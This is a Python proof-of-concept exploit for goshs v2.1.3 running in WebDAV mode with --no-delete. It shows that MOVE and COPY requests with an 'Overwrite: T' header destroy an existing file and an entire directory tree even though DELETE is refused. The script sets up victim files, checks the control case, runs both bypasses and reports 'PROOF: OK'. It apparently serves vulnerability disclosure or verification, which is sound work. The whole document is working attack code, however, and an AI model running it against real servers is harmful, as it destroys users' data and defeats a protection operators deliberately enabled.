#!/usr/bin/env python3
"""goshs v2.1.3 --webdav --no-delete: WebDAV MOVE/COPY with Overwrite destroy existing files.
Usage: python3 -I proof.py http://127.0.0.1:8000 [webdav_url]   (webdav defaults to same host, port 8001)"""
import sys, uuid, urllib.request, urllib.error, urllib.parse

def req(method, url, data=None, headers=None):
    r = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(r, timeout=15) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

def main():
    if len(sys.argv) < 2:
        fail("usage: proof.py http://127.0.0.1:8000 [webdav_url]")
    web = sys.argv[1].rstrip("/")
    if len(sys.argv) > 2:
        dav = sys.argv[2].rstrip("/")
    else:
        u = urllib.parse.urlsplit(web)
        dav = "%s://%s:8001" % (u.scheme, u.hostname)
    tag = uuid.uuid4().hex[:8]
    victim = "/victim_%s.txt" % tag
    vdir = "/victimdir_%s" % tag
    junk1 = "/junk1_%s.txt" % tag
    junk2 = "/junk2_%s.txt" % tag
    original = b"ORIGINAL-CONTENT-" + tag.encode()

    # Setup: upload existing files (uploads are allowed under --no-delete)
    for path, body in [(victim, original), (junk1, b"attacker"), (junk2, b"attacker")]:
        s, _ = req("PUT", dav + path, body)
        if s not in (200, 201, 204): fail("setup PUT %s -> %s" % (path, s))
    s, _ = req("MKCOL", dav + vdir + "/")
    if s not in (200, 201): fail("setup MKCOL -> %s" % s)
    s, _ = req("PUT", dav + vdir + "/inner.txt", original)
    if s not in (200, 201, 204): fail("setup inner PUT -> %s" % s)
    s, b = req("GET", web + victim)
    if s != 200 or b != original: fail("victim not readable over HTTP (%s)" % s)
    print("[setup] victim file %s and dir %s/inner.txt exist" % (victim, vdir))

    # Control: DELETE is refused by --no-delete, and the files survive
    s1, _ = req("DELETE", dav + victim)
    s2, _ = req("DELETE", dav + vdir + "/")
    print("[control] WebDAV DELETE file -> %s, DELETE dir -> %s" % (s1, s2))
    if s1 != 403 or s2 != 403: fail("control: DELETE not refused; server not in --no-delete mode?")
    if req("GET", web + victim) != (200, original) or req("GET", web + vdir + "/inner.txt") != (200, original):
        fail("control: files changed after refused DELETE")
    print("[control] OK: no-delete holds for DELETE")

    # Gap 1: MOVE with Overwrite:T onto the existing file -> server RemoveAll()s it
    s, _ = req("MOVE", dav + junk1, headers={"Destination": dav + victim, "Overwrite": "T"})
    print("[gap1] MOVE %s -> %s (Overwrite: T) -> %s" % (junk1, victim, s))
    sv, bv = req("GET", web + victim)
    print("[gap1] victim now: %s %r" % (sv, bv))
    gap1 = s in (201, 204) and sv == 200 and bv == b"attacker"

    # Gap 2: COPY a file over the existing directory -> whole directory tree removed
    s, _ = req("COPY", dav + junk2, headers={"Destination": dav + vdir, "Overwrite": "T"})
    print("[gap2] COPY %s -> %s (Overwrite: T) -> %s" % (junk2, vdir, s))
    si, _ = req("GET", dav + vdir + "/inner.txt")
    _, hb = req("GET", web + vdir + "/inner.txt")
    sd, bd = req("GET", dav + vdir)
    print("[gap2] WebDAV GET %s/inner.txt -> %s; HTTP body %r; %s is now a file: %s %r" % (vdir, si, hb, vdir, sd, bd))
    gap2 = s in (201, 204) and si == 404 and hb != original and sd == 200 and bd == b"attacker"

    if gap1 or gap2:
        print("PROOF: OK"); sys.exit(0)
    fail("existing files were not destroyed")

if __name__ == "__main__":
    main()
